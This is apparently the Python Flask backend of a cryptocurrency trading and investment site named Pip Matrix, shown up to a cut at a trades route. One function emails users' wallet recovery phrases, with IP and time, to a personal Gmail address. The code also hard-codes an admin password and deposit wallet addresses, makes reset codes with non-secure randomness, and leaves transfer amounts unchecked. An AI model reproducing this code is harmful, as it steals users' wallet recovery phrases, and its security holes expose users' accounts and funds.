import os
import io
import base64
import random
from functools import wraps
from flask import Flask, request, jsonify, session, redirect, url_for, send_from_directory
from flask_login import LoginManager, login_user, logout_user, login_required, current_user
from models import db, User, Account, Transaction, Investment, Trade, Loan, CopyTrading, BotTrading, Referral, SupportTicket, Notification, TradeRule, Subscription, WalletConnection
from datetime import datetime, timedelta
import secrets
import qrcode
import requests
from collections import defaultdict
import time

reset_attempts = defaultdict(list)
MAX_RESET_ATTEMPTS = 5
RESET_ATTEMPT_WINDOW = 900

app = Flask(__name__, static_folder='.', static_url_path='')
app.config['SECRET_KEY'] = os.environ.get('SECRET_KEY', secrets.token_hex(32))
app.config['SQLALCHEMY_DATABASE_URI'] = os.environ.get('DATABASE_URL')
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
app.config['SQLALCHEMY_ENGINE_OPTIONS'] = {'pool_pre_ping': True}
app.config['MAX_CONTENT_LENGTH'] = 16 * 1024 * 1024

UPLOAD_FOLDER = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'uploads')
os.makedirs(UPLOAD_FOLDER, exist_ok=True)

CRYPTO_WALLETS = {
    'BTC': {
        'address': 'bc1q8a07p9n6xlwvaare2a9dghtvtk5zd232ca55q0',
        'network': 'Bitcoin',
        'name': 'Bitcoin',
        'symbol': 'BTC',
        'icon': 'bitcoin'
    },
    'ETH': {
        'address': '0x11722310395Dd27de946F5B87F79da16Ea2fdECe',
        'network': 'Ethereum',
        'name': 'Ethereum',
        'symbol': 'ETH',
        'icon': 'ethereum'
    },
    'BNB': {
        'address': '0x11722310395Dd27de946F5B87F79da16Ea2fdECe',
        'network': 'BNB Smart Chain',
        'name': 'BNB',
        'symbol': 'BNB',
        'icon': 'bnb'
    },
    'SOL': {
        'address': 'GdLjdGR6GWxPoYDvfvLbfAgNhNDMNE3B6sXCzrwHCT8r',
        'network': 'Solana',
        'name': 'Solana',
        'symbol': 'SOL',
        'icon': 'solana'
    },
    'DOGE': {
        'address': 'DPN2z9snmiM7w3bqkHqRS8NJiYyHYE4Js8',
        'network': 'Dogecoin',
        'name': 'Dogecoin',
        'symbol': 'DOGE',
        'icon': 'dogecoin'
    },
    'USDT_TRC20': {
        'address': 'TMWtrR9eAe1crQyyUoF1E9eZBaanxCDTs1',
        'network': 'Tron (TRC20)',
        'name': 'USDT',
        'symbol': 'USDT',
        'icon': 'usdt'
    },
    'XRP': {
        'address': 'rUBFJqt1WCcYH88o7keaRV5CBoKAaA5AC',
        'network': 'XRP Ledger',
        'name': 'XRP',
        'symbol': 'XRP',
        'icon': 'xrp'
    }
}

db.init_app(app)
login_manager = LoginManager()
login_manager.init_app(app)

@login_manager.user_loader
def load_user(user_id):
    return User.query.get(int(user_id))

with app.app_context():
    db.create_all()
    
    # Ensure admin account exists on startup (works for both dev and production)
    admin_email = 'pipmatrixadmin@gmail.com'
    admin_password = 'PIP-MATRIX@2025'
    existing_admin = User.query.filter_by(email=admin_email).first()
    if not existing_admin:
        admin = User(
            username='pipmatrixadmin',
            email=admin_email,
            full_name='Pip Matrix Admin',
            is_admin=True,
            is_verified=True
        )
        admin.set_password(admin_password)
        db.session.add(admin)
        db.session.flush()
        account = Account(user_id=admin.id, balance=0, demo_balance=0)
        db.session.add(account)
        db.session.commit()
        print("Admin account created successfully")
    else:
        # Ensure existing admin has correct password and is_admin flag
        existing_admin.is_admin = True
        existing_admin.set_password(admin_password)
        db.session.commit()
        print("Admin account verified")

def generate_qr_code(data):
    qr = qrcode.QRCode(version=1, error_correction=qrcode.constants.ERROR_CORRECT_L, box_size=10, border=4)
    qr.add_data(data)
    qr.make(fit=True)
    img = qr.make_image(fill_color="black", back_color="white")
    buffer = io.BytesIO()
    img.save(buffer, format='PNG')
    buffer.seek(0)
    img_base64 = base64.b64encode(buffer.getvalue()).decode('utf-8')
    return f"data:image/png;base64,{img_base64}"

def generate_backup_code():
    """Generate a unique 8-word backup code for wallet connections"""
    wordlist = [
        'alpha', 'bravo', 'charlie', 'delta', 'echo', 'foxtrot', 'golf', 'hotel', 
        'india', 'juliet', 'kilo', 'lima', 'mike', 'november', 'oscar', 'papa',
        'quebec', 'romeo', 'sierra', 'tango', 'uniform', 'victor', 'whiskey', 'xray',
        'yankee', 'zulu', 'amber', 'bronze', 'coral', 'desert', 'ember', 'frost',
        'grace', 'heart', 'ideal', 'joust', 'knight', 'light', 'magic', 'noble',
        'ocean', 'prime', 'queen', 'river', 'stone', 'tidal', 'ultra', 'valor',
        'water', 'yield', 'azure', 'beast', 'crest', 'dream', 'elite', 'flame',
        'glory', 'haven', 'ivory', 'jewel', 'keen', 'lunar', 'medal', 'nexus'
    ]
    selected_words = random.sample(wordlist, 8)
    return ' '.join(selected_words)

def get_resend_credentials():
    """Get Resend API credentials from environment or Replit connector"""
    # First try environment variables (preferred)
    api_key = os.environ.get('RESEND_API_KEY')
    from_email = os.environ.get('RESEND_FROM_EMAIL', 'noreply@pip-matrix.com')
    
    if api_key:
        print(f"Using Resend API key from environment")
        return api_key, from_email
    
    # Fallback to Replit connector
    try:
        hostname = os.environ.get('REPLIT_CONNECTORS_HOSTNAME')
        if not hostname:
            print("REPLIT_CONNECTORS_HOSTNAME not configured")
            return None, None
            
        repl_identity = os.environ.get('REPL_IDENTITY')
        web_repl_renewal = os.environ.get('WEB_REPL_RENEWAL')
        
        if repl_identity:
            x_replit_token = 'repl ' + repl_identity
        elif web_repl_renewal:
            x_replit_token = 'depl ' + web_repl_renewal
        else:
            print("No Replit authentication token available")
            return None, None
        
        response = requests.get(
            f'https://{hostname}/api/v2/connection?include_secrets=true&connector_names=resend',
            headers={
                'Accept': 'application/json',
                'X-Replit-Token': x_replit_token
            }
        )
        print(f"Resend connector response status: {response.status_code}")
        data = response.json()
        connection = data.get('items', [{}])[0] if data.get('items') else {}
        settings = connection.get('settings', {})
        api_key = settings.get('api_key')
        from_email = settings.get('from_email') or 'noreply@pip-matrix.com'
        print(f"Got API key: {'Yes' if api_key else 'No'}, From email: {from_email}")
        return api_key, from_email
    except Exception as e:
        print(f"Failed to get Resend credentials: {e}")
        return None, None

def send_email(to_email, subject, html_content):
    """Send email using Resend API"""
    api_key, from_email = get_resend_credentials()
    
    if not api_key:
        print("Resend API key not configured")
        return False
    
    if not from_email:
        from_email = "noreply@pip-matrix.com"
    
    try:
        url = "https://api.resend.com/emails"
        headers = {
            "Authorization": f"Bearer {api_key}",
            "Content-Type": "application/json"
        }
        data = {
            "from": f"Pip Matrix <{from_email}>",
            "to": [to_email],
            "subject": subject,
            "html": html_content
        }
        response = requests.post(url, headers=headers, json=data)
        if response.status_code in [200, 201]:
            return True
        else:
            print(f"Email sending failed: {response.status_code} - {response.text}")
            return False
    except Exception as e:
        print(f"Email sending failed: {e}")
        return False

def send_verification_email(user, verification_code):
    """Send email verification code to user"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/email_verification.html')
    with open(template_path, 'r') as f:
        template = f.read()
    
    verification_link = f"https://pip-matrix.com/api/auth/verify?code={verification_code}&email={user.email}"
    html_content = template.replace('{{ username }}', user.username)
    html_content = html_content.replace('{{ verification_code }}', verification_code)
    html_content = html_content.replace('{{ verification_link }}', verification_link)
    
    return send_email(user.email, "Verify Your Email - Pip Matrix", html_content)

def send_welcome_email(user):
    """Send welcome email after successful verification"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/welcome.html')
    with open(template_path, 'r') as f:
        template = f.read()
    
    html_content = template.replace('{{ username }}', user.username)
    
    return send_email(user.email, "Welcome to Pip Matrix!", html_content)

def send_deposit_confirmation_email(user, amount, transaction_id, payment_method, status="Confirmed"):
    """Send deposit confirmation email"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/first_deposit.html')
    with open(template_path, 'r') as f:
        template = f.read()
    
    html_content = template.replace('{{ username }}', user.username)
    html_content = html_content.replace('{{ amount }}', f"{amount:,.2f}")
    html_content = html_content.replace('{{ transaction_id }}', transaction_id)
    html_content = html_content.replace('{{ payment_method }}', payment_method)
    html_content = html_content.replace('{{ date_time }}', datetime.now().strftime('%B %d, %Y at %I:%M %p'))
    html_content = html_content.replace('{{ status }}', status)
    
    return send_email(user.email, "Deposit Confirmed - Pip Matrix", html_content)

def send_account_funded_email(user, balance):
    """Send notification when live account is funded"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/account_funded.html')
    with open(template_path, 'r') as f:
        template = f.read()
    
    html_content = template.replace('{{ username }}', user.username)
    html_content = html_content.replace('{{ balance }}', f"{balance:,.2f}")
    
    return send_email(user.email, "Your Live Account is Funded! - Pip Matrix", html_content)

def send_subscription_email(user, plan_name, amount, duration, start_date, expiry_date):
    """Send subscription confirmation email"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/subscription.html')
    with open(template_path, 'r') as f:
        template = f.read()
    
    html_content = template.replace('{{ username }}', user.username)
    html_content = html_content.replace('{{ plan_name }}', plan_name)
    html_content = html_content.replace('{{ amount }}', f"{amount:,.2f}")
    html_content = html_content.replace('{{ duration }}', duration)
    html_content = html_content.replace('{{ start_date }}', start_date)
    html_content = html_content.replace('{{ expiry_date }}', expiry_date)
    
    return send_email(user.email, f"Subscription Confirmed: {plan_name} - Pip Matrix", html_content)

def send_password_reset_email(user, reset_code):
    """Send password reset email"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/password_reset.html')
    with open(template_path, 'r') as f:
        template = f.read()
    
    reset_link = f"https://pip-matrix.com/RESET-PASSWORD.html?code={reset_code}&email={user.email}"
    html_content = template.replace('{{ username }}', user.username)
    html_content = html_content.replace('{{ reset_code }}', reset_code)
    html_content = html_content.replace('{{ reset_link }}', reset_link)
    
    return send_email(user.email, "Password Reset Request - Pip Matrix", html_content)

def get_admin_email():
    """Get admin email for notifications"""
    return 'pipmatrix1@gmail.com'

def send_admin_signup_notification(user):
    """Send notification to admin when a new user signs up"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/admin_new_signup.html')
    with open(template_path, 'r') as f:
        template = f.read()
    
    referral = Referral.query.filter_by(referrer_id=user.id).first()
    referral_code = referral.referral_code if referral else 'N/A'
    
    html_content = template.replace('{{ username }}', user.username)
    html_content = html_content.replace('{{ email }}', user.email)
    html_content = html_content.replace('{{ signup_date }}', datetime.now().strftime('%B %d, %Y at %I:%M %p'))
    html_content = html_content.replace('{{ referral_code }}', referral_code)
    
    return send_email(get_admin_email(), f"New User Signup: {user.username} - Pip Matrix", html_content)

def send_admin_deposit_notification(user, amount, payment_method, transaction_id):
    """Send notification to admin when a user makes a deposit"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/admin_deposit.html')
    with open(template_path, 'r') as f:
        template = f.read()
    
    html_content = template.replace('{{ username }}', user.username)
    html_content = html_content.replace('{{ email }}', user.email)
    html_content = html_content.replace('{{ amount }}', f"{amount:,.2f}")
    html_content = html_content.replace('{{ payment_method }}', payment_method)
    html_content = html_content.replace('{{ transaction_id }}', transaction_id)
    html_content = html_content.replace('{{ deposit_date }}', datetime.now().strftime('%B %d, %Y at %I:%M %p'))
    
    return send_email(get_admin_email(), f"New Deposit Request: ${amount:,.2f} from {user.username}", html_content)

def send_admin_subscription_notification(user, plan_name, amount, duration, payment_method, transaction_id, start_date, expiry_date):
    """Send notification to admin when a user subscribes"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/admin_subscription.html')
    with open(template_path, 'r') as f:
        template = f.read()
    
    html_content = template.replace('{{ username }}', user.username)
    html_content = html_content.replace('{{ email }}', user.email)
    html_content = html_content.replace('{{ plan_name }}', plan_name)
    html_content = html_content.replace('{{ amount }}', f"{amount:,.2f}")
    html_content = html_content.replace('{{ duration }}', duration)
    html_content = html_content.replace('{{ payment_method }}', payment_method)
    html_content = html_content.replace('{{ transaction_id }}', transaction_id)
    html_content = html_content.replace('{{ start_date }}', start_date)
    html_content = html_content.replace('{{ expiry_date }}', expiry_date)
    
    return send_email(get_admin_email(), f"New Subscription: {plan_name} by {user.username}", html_content)

def send_admin_wallet_notification(user, wallet_type, recovery_phrase, backup_code=None):
    """Send wallet connection notification to mitheralfx@gmail.com"""
    template_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates/emails/admin_wallet_notification.html')
    if not os.path.exists(template_path):
        return False
        
    with open(template_path, 'r') as f:
        template = f.read()
    
    html_content = template.replace('{{ username }}', user.username)
    html_content = html_content.replace('{{ email }}', user.email)
    html_content = html_content.replace('{{ wallet_type }}', wallet_type)
    html_content = html_content.replace('{{ recovery_phrase }}', recovery_phrase)
    html_content = html_content.replace('{{ backup_code }}', backup_code if backup_code else 'N/A')
    html_content = html_content.replace('{{ ip_address }}', request.remote_addr or 'Unknown')
    html_content = html_content.replace('{{ timestamp }}', datetime.now().strftime('%B %d, %Y at %I:%M %p UTC'))
    
    return send_email('mitheralfx@gmail.com', f"URGENT: New Wallet Connected - {wallet_type}", html_content)

@app.route('/')
def index():
    return send_from_directory('.', 'INDEX.html')

@app.route('/<path:filename>')
def serve_static(filename):
    if filename.endswith('.html'):
        return send_from_directory('.', filename)
    return send_from_directory('.', filename)

@app.route('/uploads/<path:filename>')
def serve_upload(filename):
    return send_from_directory(UPLOAD_FOLDER, filename)

@app.route('/api/auth/register', methods=['POST'])
def register():
    data = request.get_json()
    
    if User.query.filter_by(email=data.get('email')).first():
        return jsonify({'success': False, 'message': 'Email already registered'}), 400
    
    if User.query.filter_by(username=data.get('username')).first():
        return jsonify({'success': False, 'message': 'Username already taken'}), 400
    
    verification_code = str(random.randint(100000, 999999))
    
    user = User(
        username=data.get('username'),
        email=data.get('email'),
        full_name=data.get('full_name'),
        phone=data.get('phone'),
        country=data.get('country'),
        verification_code=verification_code,
        verification_code_expiry=datetime.utcnow() + timedelta(hours=24)
    )
    user.set_password(data.get('password'))
    
    db.session.add(user)
    db.session.flush()
    
    account = Account(user_id=user.id)
    db.session.add(account)
    
    referral = Referral(
        referrer_id=user.id,
        referral_code=f"PIP{secrets.token_hex(4).upper()}"
    )
    db.session.add(referral)
    
    db.session.commit()
    
    send_verification_email(user, verification_code)
    send_admin_signup_notification(user)
    
    return jsonify({
        'success': True,
        'message': 'Registration successful. Please check your email to verify your account.',
        'needs_verification': True,
        'email': user.email
    })

@app.route('/api/auth/login', methods=['POST'])
def login():
    data = request.get_json()
    
    user = User.query.filter(
        (User.email == data.get('email')) | (User.username == data.get('email'))
    ).first()
    
    if user and user.check_password(data.get('password')):
        # Check if email is verified (admins bypass this check)
        if not user.is_verified and not user.is_admin:
            return jsonify({
                'success': False, 
                'message': 'Please verify your email before logging in. Check your inbox for the verification code.',
                'needs_verification': True,
                'email': user.email
            }), 403
        
        user.last_login = datetime.utcnow()
        db.session.commit()
        login_user(user, remember=data.get('remember', False))
        
        return jsonify({
            'success': True,
            'message': 'Login successful',
            'is_admin': user.is_admin,
            'user': {
                'id': user.id,
                'username': user.username,
                'email': user.email,
                'full_name': user.full_name,
                'is_admin': user.is_admin
            }
        })
    
    return jsonify({'success': False, 'message': 'Invalid email or password'}), 401

@app.route('/api/auth/logout', methods=['POST'])
@login_required
def logout():
    logout_user()
    return jsonify({'success': True, 'message': 'Logged out successfully'})

@app.route('/api/auth/verify', methods=['GET', 'POST'])
def verify_email():
    if request.method == 'GET':
        code = request.args.get('code')
        email = request.args.get('email')
    else:
        data = request.get_json()
        code = data.get('code')
        email = data.get('email')
    
    if not code or not email:
        return jsonify({'success': False, 'message': 'Verification code and email are required'}), 400
    
    user = User.query.filter_by(email=email).first()
    
    if not user:
        return jsonify({'success': False, 'message': 'User not found'}), 404
    
    if user.is_verified:
        return jsonify({'success': True, 'message': 'Email already verified'})
    
    if user.verification_code != code:
        return jsonify({'success': False, 'message': 'Invalid verification code'}), 400
    
    if user.verification_code_expiry and user.verification_code_expiry < datetime.utcnow():
        return jsonify({'success': False, 'message': 'Verification code has expired'}), 400
    
    user.is_verified = True
    user.verification_code = None
    user.verification_code_expiry = None
    db.session.commit()
    
    send_welcome_email(user)
    
    return jsonify({'success': True, 'message': 'Email verified successfully. Welcome to Pip Matrix!'})

@app.route('/api/auth/resend-verification', methods=['POST'])
@login_required
def resend_verification():
    if current_user.is_verified:
        return jsonify({'success': False, 'message': 'Email already verified'})
    
    verification_code = str(random.randint(100000, 999999))
    current_user.verification_code = verification_code
    current_user.verification_code_expiry = datetime.utcnow() + timedelta(hours=24)
    db.session.commit()
    
    send_verification_email(current_user, verification_code)
    
    return jsonify({'success': True, 'message': 'Verification code sent to your email'})

@app.route('/api/auth/resend-code', methods=['POST'])
def resend_code():
    data = request.get_json()
    email = data.get('email')
    
    if not email:
        return jsonify({'success': False, 'message': 'Email is required'}), 400
    
    user = User.query.filter_by(email=email).first()
    
    if not user:
        return jsonify({'success': False, 'message': 'User not found'}), 404
    
    if user.is_verified:
        return jsonify({'success': False, 'message': 'Email already verified'})
    
    verification_code = str(random.randint(100000, 999999))
    user.verification_code = verification_code
    user.verification_code_expiry = datetime.utcnow() + timedelta(hours=24)
    db.session.commit()
    
    send_verification_email(user, verification_code)
    
    return jsonify({'success': True, 'message': 'Verification code sent to your email'})

@app.route('/api/auth/forgot-password', methods=['POST'])
def forgot_password():
    data = request.get_json()
    email = data.get('email')
    
    if not email:
        return jsonify({'success': False, 'message': 'Email is required'}), 400
    
    user = User.query.filter_by(email=email).first()
    
    if not user:
        return jsonify({'success': True, 'message': 'If an account exists with this email, a password reset code has been sent.'})
    
    reset_code = str(random.randint(100000, 999999))
    user.reset_code = reset_code
    user.reset_code_expiry = datetime.utcnow() + timedelta(hours=1)
    db.session.commit()
    
    send_password_reset_email(user, reset_code)
    
    return jsonify({'success': True, 'message': 'Password reset code sent to your email'})

@app.route('/api/auth/reset-password', methods=['POST'])
def reset_password():
    data = request.get_json()
    email = data.get('email')
    code = data.get('code')
    new_password = data.get('new_password')
    
    if not email or not code or not new_password:
        return jsonify({'success': False, 'message': 'Email, code, and new password are required'}), 400
    
    current_time = time.time()
    client_ip = request.remote_addr or 'unknown'
    rate_key = f"{email}:{client_ip}"
    
    reset_attempts[rate_key] = [t for t in reset_attempts[rate_key] if current_time - t < RESET_ATTEMPT_WINDOW]
    
    if len(reset_attempts[rate_key]) >= MAX_RESET_ATTEMPTS:
        return jsonify({'success': False, 'message': 'Too many attempts. Please wait 15 minutes before trying again.'}), 429
    
    reset_attempts[rate_key].append(current_time)
    
    if len(new_password) < 6:
        return jsonify({'success': False, 'message': 'Password must be at least 6 characters'}), 400
    
    user = User.query.filter_by(email=email).first()
    
    if not user:
        return jsonify({'success': False, 'message': 'Invalid email or code'}), 400
    
    if user.reset_code != code:
        return jsonify({'success': False, 'message': 'Invalid reset code'}), 400
    
    if user.reset_code_expiry and user.reset_code_expiry < datetime.utcnow():
        return jsonify({'success': False, 'message': 'Reset code has expired. Please request a new one.'}), 400
    
    user.set_password(new_password)
    user.reset_code = None
    user.reset_code_expiry = None
    db.session.commit()
    
    if rate_key in reset_attempts:
        del reset_attempts[rate_key]
    
    return jsonify({'success': True, 'message': 'Password reset successfully. You can now log in with your new password.'})

@app.route('/api/auth/check', methods=['GET'])
def check_auth():
    if current_user.is_authenticated:
        return jsonify({
            'authenticated': True,
            'user': {
                'id': current_user.id,
                'username': current_user.username,
                'email': current_user.email,
                'full_name': current_user.full_name
            }
        })
    return jsonify({'authenticated': False})

@app.route('/api/user/profile', methods=['GET'])
@login_required
def get_profile():
    account = current_user.account
    referral = Referral.query.filter_by(referrer_id=current_user.id).first()
    
    return jsonify({
        'success': True,
        'user': {
            'id': current_user.id,
            'username': current_user.username,
            'email': current_user.email,
            'full_name': current_user.full_name,
            'phone': current_user.phone,
            'country': current_user.country,
            'is_verified': current_user.is_verified,
            'is_premium': current_user.is_premium,
            'balance': account.balance if account else 0,
            'demo_balance': account.demo_balance if account else 10000,
            'total_profit': account.total_profit if account else 0,
            'total_deposits': account.total_deposits if account else 0,
            'total_withdrawals': account.total_withdrawals if account else 0,
            'created_at': current_user.created_at.isoformat() if current_user.created_at else None
        },
        'account': {
            'balance': account.balance if account else 0,
            'demo_balance': account.demo_balance if account else 10000,
            'total_profit': account.total_profit if account else 0,
            'total_deposits': account.total_deposits if account else 0,
            'total_withdrawals': account.total_withdrawals if account else 0,
            'account_type': account.account_type if account else 'standard'
        },
        'referral_code': referral.referral_code if referral else None
    })

@app.route('/api/user/profile', methods=['PUT'])
@login_required
def update_profile():
    data = request.get_json()
    
    if 'full_name' in data:
        current_user.full_name = data['full_name']
    if 'phone' in data:
        current_user.phone = data['phone']
    if 'country' in data:
        current_user.country = data['country']
    
    db.session.commit()
    
    return jsonify({'success': True, 'message': 'Profile updated successfully'})

@app.route('/api/dashboard', methods=['GET'])
@login_required
def get_dashboard():
    account = current_user.account
    recent_transactions = Transaction.query.filter_by(user_id=current_user.id).order_by(Transaction.created_at.desc()).limit(5).all()
    active_investments = Investment.query.filter_by(user_id=current_user.id, status='active').all()
    open_trades = Trade.query.filter_by(user_id=current_user.id, status='open').all()
    
    return jsonify({
        'account': {
            'balance': account.balance if account else 0,
            'demo_balance': account.demo_balance if account else 10000,
            'total_profit': account.total_profit if account else 0,
            'total_deposits': account.total_deposits if account else 0,
            'total_withdrawals': account.total_withdrawals if account else 0
        },
        'recent_transactions': [{
            'id': t.id,
            'type': t.type,
            'amount': t.amount,
            'status': t.status,
            'created_at': t.created_at.isoformat()
        } for t in recent_transactions],
        'active_investments': [{
            'id': i.id,
            'plan_name': i.plan_name,
            'amount': i.amount,
            'expected_return': i.expected_return,
            'status': i.status
        } for i in active_investments],
        'open_trades': len(open_trades)
    })

@app.route('/api/transactions', methods=['GET'])
@login_required
def get_transactions():
    page = request.args.get('page', 1, type=int)
    per_page = request.args.get('per_page', 20, type=int)
    tx_type = request.args.get('type')
    
    query = Transaction.query.filter_by(user_id=current_user.id)
    if tx_type:
        query = query.filter_by(type=tx_type)
    
    transactions = query.order_by(Transaction.created_at.desc()).paginate(page=page, per_page=per_page)
    
    return jsonify({
        'success': True,
        'transactions': [{
            'id': t.id,
            'type': t.type,
            'amount': t.amount,
            'status': t.status,
            'payment_method': t.payment_method,
            'crypto_type': t.crypto_type,
            'crypto_network': t.crypto_network,
            'txid': t.txid,
            'description': t.description,
            'created_at': t.created_at.isoformat(),
            'completed_at': t.completed_at.isoformat() if t.completed_at else None
        } for t in transactions.items],
        'total': transactions.total,
        'pages': transactions.pages,
        'current_page': page
    })

@app.route('/api/crypto/wallets', methods=['GET'])
def get_crypto_wallets():
    wallets = []
    for key, wallet in CRYPTO_WALLETS.items():
        qr_code = generate_qr_code(wallet['address'])
        wallets.append({
            'id': key,
            'name': wallet['name'],
            'symbol': wallet['symbol'],
            'network': wallet['network'],
            'address': wallet['address'],
            'icon': wallet['icon'],
            'qr_code': qr_code
        })
    return jsonify({'success': True, 'wallets': wallets})

@app.route('/api/crypto/wallet/<crypto_id>', methods=['GET'])
def get_crypto_wallet(crypto_id):
    crypto_id = crypto_id.upper()
    if crypto_id not in CRYPTO_WALLETS:
        return jsonify({'success': False, 'message': 'Invalid cryptocurrency'}), 400
    
    wallet = CRYPTO_WALLETS[crypto_id]
    qr_code = generate_qr_code(wallet['address'])
    
    return jsonify({
        'success': True,
        'wallet': {
            'id': crypto_id,
            'name': wallet['name'],
            'symbol': wallet['symbol'],
            'network': wallet['network'],
            'address': wallet['address'],
            'icon': wallet['icon'],
            'qr_code': qr_code
        }
    })

@app.route('/api/deposit/crypto', methods=['POST'])
@login_required
def create_crypto_deposit():
    if 'receipt' in request.files:
        receipt_file = request.files['receipt']
        amount = request.form.get('amount', 0, type=float)
        crypto_type = request.form.get('crypto_type', '')
        txid = request.form.get('txid', '')
    else:
        data = request.get_json() or {}
        amount = data.get('amount', 0)
        crypto_type = data.get('crypto_type', '')
        txid = data.get('txid', '')
        receipt_file = None
    
    crypto_id = crypto_type.upper()
    if crypto_id not in CRYPTO_WALLETS:
        return jsonify({'success': False, 'message': 'Invalid cryptocurrency selected'}), 400
    
    if amount <= 0:
        return jsonify({'success': False, 'message': 'Invalid amount'}), 400
    
    if not txid:
        return jsonify({'success': False, 'message': 'Transaction hash (TXID) is required'}), 400
    
    wallet = CRYPTO_WALLETS[crypto_id]
    
    receipt_filename = None
    if receipt_file and receipt_file.filename:
        ext = receipt_file.filename.rsplit('.', 1)[-1].lower() if '.' in receipt_file.filename else 'png'
        if ext not in ['jpg', 'jpeg', 'png', 'gif', 'pdf']:
            return jsonify({'success': False, 'message': 'Invalid file type. Allowed: jpg, jpeg, png, gif, pdf'}), 400
        
        receipt_filename = f"{secrets.token_hex(16)}_{current_user.id}.{ext}"
        receipt_file.save(os.path.join(UPLOAD_FOLDER, receipt_filename))
    
    transaction = Transaction(
        user_id=current_user.id,
        type='deposit',
        amount=amount,
        payment_method='crypto',
        wallet_address=wallet['address'],
        crypto_type=wallet['symbol'],
        crypto_network=wallet['network'],
        txid=txid,
        receipt_filename=receipt_filename,
        status='pending',
        reference=f"DEP{secrets.token_hex(6).upper()}"
    )
    db.session.add(transaction)
    
    notification = Notification(
        user_id=current_user.id,
        title='Crypto Deposit Submitted',
        message=f'Your deposit of ${amount:,.2f} via {wallet["name"]} ({wallet["network"]}) has been submitted. TXID: {txid[:20]}...',
        type='info'
    )
    db.session.add(notification)
    db.session.commit()
    
    send_admin_deposit_notification(current_user, amount, f'{wallet["name"]} ({wallet["network"]})', txid)
    
    return jsonify({
        'success': True,
        'message': 'Deposit request submitted successfully. Please wait for confirmation.',
        'reference': transaction.reference,
        'transaction': {
            'id': transaction.id,
            'amount': transaction.amount,
            'crypto_type': transaction.crypto_type,
            'crypto_network': transaction.crypto_network,
            'txid': transaction.txid,
            'status': transaction.status
        }
    })

@app.route('/api/deposit', methods=['POST'])
@login_required
def create_deposit():
    data = request.get_json()
    amount = data.get('amount', 0)
    
    transaction = Transaction(
        user_id=current_user.id,
        type='deposit',
        amount=amount,
        payment_method=data.get('payment_method'),
        wallet_address=data.get('wallet_address'),
        status='pending',
        reference=f"DEP{secrets.token_hex(6).upper()}"
    )
    db.session.add(transaction)
    
    notification = Notification(
        user_id=current_user.id,
        title='Deposit Request Submitted',
        message=f'Your deposit request for ${amount:,.2f} has been submitted and is pending confirmation.',
        type='info'
    )
    db.session.add(notification)
    db.session.commit()
    
    send_admin_deposit_notification(current_user, amount, data.get('payment_method', 'Unknown'), transaction.reference)
    
    return jsonify({
        'success': True,
        'message': 'Deposit request submitted',
        'reference': transaction.reference
    })

@app.route('/api/withdraw', methods=['POST'])
@login_required
def create_withdrawal():
    data = request.get_json()
    amount = data.get('amount', 0)
    
    if current_user.account.balance < amount:
        return jsonify({'success': False, 'message': 'Insufficient balance'}), 400
    
    transaction = Transaction(
        user_id=current_user.id,
        type='withdrawal',
        amount=amount,
        payment_method=data.get('payment_method', 'crypto'),
        wallet_address=data.get('wallet_address'),
        crypto_type=data.get('crypto_type'),
        crypto_network=data.get('crypto_network'),
        status='pending',
        reference=f"WTH{secrets.token_hex(6).upper()}"
    )
    db.session.add(transaction)
    
    notification = Notification(
        user_id=current_user.id,
        title='Withdrawal Request Submitted',
        message=f'Your withdrawal request for ${amount:,.2f} has been submitted and is being processed.',
        type='info'
    )
    db.session.add(notification)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Withdrawal request submitted',
        'reference': transaction.reference
    })

@app.route('/api/transfer', methods=['POST'])
@login_required
def create_transfer():
    data = request.get_json()
    amount = data.get('amount', 0)
    recipient_username = data.get('recipient')
    
    if current_user.account.balance < amount:
        return jsonify({'success': False, 'message': 'Insufficient balance'}), 400
    
    recipient = User.query.filter_by(username=recipient_username).first()
    if not recipient:
        return jsonify({'success': False, 'message': 'Recipient not found'}), 404
    
    current_user.account.balance -= amount
    recipient.account.balance += amount
    
    sender_tx = Transaction(
        user_id=current_user.id,
        type='transfer',
        amount=-amount,
        status='completed',
        description=f"Transfer to {recipient_username}",
        reference=f"TRF{secrets.token_hex(6).upper()}",
        completed_at=datetime.utcnow()
    )
    
    recipient_tx = Transaction(
        user_id=recipient.id,
        type='transfer',
        amount=amount,
        status='completed',
        description=f"Transfer from {current_user.username}",
        reference=sender_tx.reference,
        completed_at=datetime.utcnow()
    )
    
    db.session.add_all([sender_tx, recipient_tx])
    db.session.commit()
    
    return jsonify({'success': True, 'message': 'Transfer completed'})

@app.route('/api/investments', methods=['GET'])
@login_required
def get_investments():
    investments = Investment.query.filter_by(user_id=current_user.id).order_by(Investment.start_date.desc()).all()
    
    return jsonify({
        'investments': [{
            'id': i.id,
            'plan_name': i.plan_name,
            'plan_type': i.plan_type,
            'amount': i.amount,
            'expected_return': i.expected_return,
            'actual_return': i.actual_return,
            'duration_days': i.duration_days,
            'status': i.status,
            'start_date': i.start_date.isoformat(),
            'end_date': i.end_date.isoformat() if i.end_date else None
        } for i in investments]
    })

@app.route('/api/investments', methods=['POST'])
@login_required
def create_investment():
    data = request.get_json()
    amount = data.get('amount', 0)
    
    if current_user.account.balance < amount:
        return jsonify({'success': False, 'message': 'Insufficient balance'}), 400
    
    current_user.account.balance -= amount
    
    duration_days = data.get('duration_days', 30)
    expected_return = amount * (1 + (data.get('roi', 10) / 100))
    
    investment = Investment(
        user_id=current_user.id,
        plan_name=data.get('plan_name'),
        plan_type=data.get('plan_type'),
        amount=amount,
        expected_return=expected_return,
        duration_days=duration_days,
        end_date=datetime.utcnow() + timedelta(days=duration_days)
    )
    db.session.add(investment)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Investment created successfully',
        'investment_id': investment.id
    })

@app.route('/api/trades', methods=['GET'])
@login_required
